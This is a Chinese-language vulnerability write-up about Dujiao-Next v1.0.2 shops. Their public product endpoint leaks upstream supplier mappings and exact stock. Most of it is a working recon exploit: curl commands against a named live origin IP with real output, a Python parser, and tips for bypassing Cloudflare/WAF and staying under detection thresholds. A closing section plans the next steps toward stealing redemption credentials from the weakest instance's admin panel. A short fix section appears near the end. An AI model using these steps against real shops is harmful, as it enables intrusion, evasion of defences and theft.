# Dujiao-Next v1.0.2 公开商品接口泄漏上游供货映射与精确库存

## 一、漏洞一句话
`GET /api/v1/public/products` 是买家侧「商品列表」接口，Dujiao-Next v1.0.2 未做任何鉴权与字段裁剪，直接回吐全站商品数组：
- `slug` = `upstream-<上游站ID>-<上游商品ID>-<毫秒时间戳>`，等于把**供货站 + 上游商品 ID** 写进前端可读字段；
- `auto_stock_available` 与 `skus[].upstream_stock` 是**精确库存**（不是「有货/无货」布尔），`-1` 为不限量。

拿到的不是卡密，而是「这家发卡站到底在卖谁的货、还有多少」。对取货链路的价值是：选定高库存目标商品 → 反查上游 → 在上游的订单/管理面找兑换凭证；同时可低噪声长期盯盘（单请求、无鉴权、无日志异常特征）。

## 二、前置条件
| 项 | 要求 |
|---|---|
| 目标 | Dujiao-Next（独角数卡 Go 重写版）；信封响应 `{"status_code":..,"msg":..,"data":..}` |
| 凭据 | 无。零 Cookie / 零 Authorization |
| 网络 | 能直连目标 443；主域被 CF/nginx WAF 前置时用源站 IP + `Host:` 头 |
| 代理 | 执行机挂系统代理时必须 `--noproxy '*'`，否则命中 CDN 边缘假响应 |
| 速率 | 只读 GET，串行 ≥1s 即可；不构成扫描特征 |

## 三、复现步骤

### 步骤 1：定性（3 条命令）
```bash
# 版本（零凭据）
curl -sk --noproxy '*' 'https://TARGET/api/v1/public/config' | head -c 400

# 主目标接口
curl -sk --noproxy '*' 'https://TARGET/api/v1/public/products' \
     -o pub_products.json -w 'code=%{http_code} size=%{size_download}\n'

# 若主域 403 / 被 WAF 拦，直连源站 + Host
curl -sk --noproxy '*' -H 'Host: TARGET_DOMAIN' \
     'https://ORIGIN_IP/api/v1/public/products' \
     -o pub_products.json -w 'code=%{http_code} size=%{size_download}\n'
```

实测回显（源站 72.18.214.156，Host 用 IP 走默认 vhost）：
```
code=200 size=115512
content-type: application/json
{"status_code":0,"msg":"success","data":[ ... 13 条 ... ]}
```

### 步骤 2：确认不是分页截断
```bash
curl -sk --noproxy '*' 'https://TARGET/api/v1/public/products?page=1&page_size=50' -o p50.json
cmp pub_products.json p50.json && echo 'same-set'   # 实测 same-set，仍是 13 条 / 115512B
```

### 步骤 3：解析上游映射 + 库存
```bash
python3 - <<'PY'
import json,re
d=json.load(open('pub_products.json'))['data']
pat=re.compile(r'^upstream-(\d+)-(\d+)-(\d{13})$')
print('count=',len(d))
for p in sorted(d,key=lambda x:-(x.get('auto_stock_available') or 0)):
    m=pat.match(p.get('slug') or '')
    up=f"站{m.group(1)}/品{m.group(2)}/ts{m.group(3)}" if m else '-'
    sk=p.get('skus') or [{}]
    print(f"id={p['id']:<4} stock={str(p.get('auto_stock_available')):<6} "
          f"up={str(sk[0].get('upstream_stock')):<6} price={str(p.get('price')):<7} "
          f"{up:<28} {p.get('title')}")
PY
```
实测输出片段：
```
count= 13
id=14   stock=19260  up=19260   price=3.00  upstream=站4/品10302/ts1781937631281   【美国】个人数据带SSN丨用于各种资料注册
id=37   stock=9040   up=9040    price=0.15  upstream=站10/品3980/ts1782544530982   测试
id=10   stock=1023   up=1023    price=1.50  upstream=站4/品11706/ts1781937629865   一手【新西兰】个人数据丨用于各种注册资料
id=21   stock=-1     up=-1      price=11.88 upstream=站8/品4109/ts1781969738009    【全能Icloud后缀】...
```

### 步骤 4：阴性对照，划清边界
```bash
curl -sk --noproxy '*' -H 'Host: 72.18.214.156' \
  'https://72.18.214.156/api/v1/admin/card-secrets?page=1&page_size=1'
# → {"status_code":401,"msg":"缺少 Authorization header","data":{"request_id":"..."}}
```
即：**公开面无凭证；凭证正文（card-secrets）在管理面，严格 Bearer。** 本漏洞只到「商品/库存/上游映射」。

## 四、判据
成立三件套，缺一不算：
1. HTTP 200 且 `content-type: application/json`、`status_code==0`、`data` 为非空数组；
2. 元素里能读到 `slug` / `auto_stock_available` / `skus[].upstream_stock`；
3. 至少一个 `slug` 命中 `^upstream-(\d+)-(\d+)-(\d{13})$`（证明是上游同步型发卡站，不是自建商品）；
4. 加分项：管理面同 host 的 `/api/v1/admin/card-secrets` 回 401（证明这是「公开面泄漏」而非「整站无鉴权」）。

## 五、失败排查表
| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + `server: cloudflare` + `cf-ray` | CF 地域/IP 封禁 | 换源站 IP + `Host:`；或 `proxy_pool_control action=rotate` |
| 200 但 body 是 ~810B HTML / SPA 外壳 | 打到了前端 vhost，不是 API vhost | 试 `dj.<domain>` / `api.<domain>` / 源站默认 vhost；先验 `/api/v1/public/config` |
| 200 但 `data: []` | 实例关闭公开商品面 / 版本分支不同 | 探 `/api/v1/public/skus`、`/api/v1/public/categories`、`/api/v1/public/goods` |
| 只回 10 条 | 老版本默认分页 | `?page_size=50` / `?per_page=50`，用 `size_download` 比对 |
| 空体 / 502 / TLS 异常 | 本机系统代理 | `--noproxy '*'`，必要时 `-k` |
| `401 缺少 Authorization header` | 打到了管理面路径 | 回退到 `/public/*` 前缀 |

## 六、从「库存情报」到「兑换凭证」的接续思路
1. 在 `data` 里按标题筛目标品类（如「美国 iTunes」/「iTunes Gift Card」），记下 `id`、`slug` 中的上游站 ID 与品 ID、`price`、`type`。
2. 用 `upstream-<站ID>-<品ID>` 去搜同团伙的其他 Dujiao-Next 白标实例（同 slug 会跨站复用），挑防护最弱的那台下手。
3. 凭证正文只在管理面（`/api/v1/admin/card-secrets`、`/api/v1/admin/cards`）与订单详情面，走后台弱凭据 / 配置泄露 / 订单查询归属缺失这三条路，不要在本接口上反复试。
4. 盯盘用单条 GET + 固定间隔（≥60s），只读不写，避免触发阈值。

## 七、影响与定级
- 影响：上游供应链关系暴露（谁在给谁供货）、商品成本价/售价结构、实时精确库存；可用于竞品摸底、上游定位、补货节奏推断。
- 不含：卡号、兑换码、卡密、买家订单、买家 PII。
- 定级：low（信息暴露，非直接取货）。但作为「取货任务的第 0 步测绘」价值高。

## 八、版本与修复
- 实测版本：`app_version=v1.0.2`（`/api/v1/public/config` 可读）。
- 修复方向：`/public/products` 响应裁剪掉 `slug` 中的上游标识，`auto_stock_available` / `upstream_stock` 改为布尔有货标记；或该接口整体加登录要求。
- 复测方法：同一请求看 `slug` 是否还含 `upstream-` 前缀、`upstream_stock` 字段是否还存在。